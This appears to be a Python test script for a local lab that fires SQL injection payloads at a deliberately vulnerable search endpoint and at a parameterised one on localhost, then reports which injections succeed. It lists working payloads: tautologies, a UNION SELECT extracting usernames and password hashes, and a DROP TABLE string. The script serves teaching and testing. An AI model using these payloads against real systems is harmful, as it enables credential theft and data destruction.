import requests
import time

# Configuration
API_URL = "http://localhost:8000"
VULNERABLE_ENDPOINT = f"{API_URL}/search/vulnerable"
SECURE_ENDPOINT = f"{API_URL}/search/secure"

PAYLOADS = [
    # Normal request
    "Laptop",
    
    # Basic Tautology (Authentication Bypass / Show All)
    "' OR '1'='1",
    "' OR 1=1 --",
    
    # UNION Based SQL Injection (Data Extraction)
    "' UNION SELECT 1, username, password_hash, 'Admin', 'Extracted User', 0 FROM users --",
    
    # Error Based / Syntax Breaking
    "'",
    "''",
    "'; DROP TABLE products; --",
]

def run_scan(endpoint_url, endpoint_name):
    print(f"\n{'='*50}")
    print(f"Scanning Endpoint: {endpoint_name}")
    print(f"URL: {endpoint_url}")
    print(f"{'='*50}")
    
    for payload in PAYLOADS:
        print(f"\n[+] Testing Payload: {payload}")
        
        try:
            start_time = time.time()
            response = requests.get(endpoint_url, params={"q": payload})
            duration = time.time() - start_time
            
            if response.status_code == 200:
                data = response.json()
                products = data.get("products", [])
                
                print(f"    Status: 200 OK ({duration:.3f}s)")
                print(f"    Products Returned: {len(products)}")
                
                # Check if IDS was triggered (only vulnerable endpoint returns this)
                if data.get("ids_alert"):
                    print("    IDS ALERT TRIGGERED by the server!")
                
                # Simple logic to determine if injection was successful
                # If we get more than the standard 7 normal products, or if we see admin hash
                is_injected = False
                if len(products) > 7:
                    is_injected = True
                
                for p in products:
                    if p.get("is_hidden") == 1:
                        is_injected = True
                    if p.get("name") == "admin" or p.get("category") == "Admin": # UNION attack marker
                        is_injected = True
                        print(f"    CRITICAL: Extracted Admin Hash: {p.get('price')}")
                
                if is_injected:
                    print("    VULNERABILITY CONFIRMED: Payload successful!")
                else:
                    print("    Payload neutralized or no effect.")
                    
            else:
                print(f"    Status: {response.status_code}")
                print(f"    Response: {response.text}")
                
        except requests.exceptions.RequestException as e:
            print(f"    Connection Error: {e}")
            
    print("\nScan completed.")

if __name__ == "__main__":
    print("Checking if API is up...")
    try:
        requests.get(f"{API_URL}/health")
        print("API is running. Starting scans...\n")
        
        run_scan(VULNERABLE_ENDPOINT, "Vulnerable Search API")
        time.sleep(1)
        run_scan(SECURE_ENDPOINT, "Secure Search API (Parameterized)")
        
    except requests.exceptions.ConnectionError:
        print("Error: API is not running. Please start the FastAPI server first:")
        print("   cd backend")
        print("   uvicorn main:app --reload")
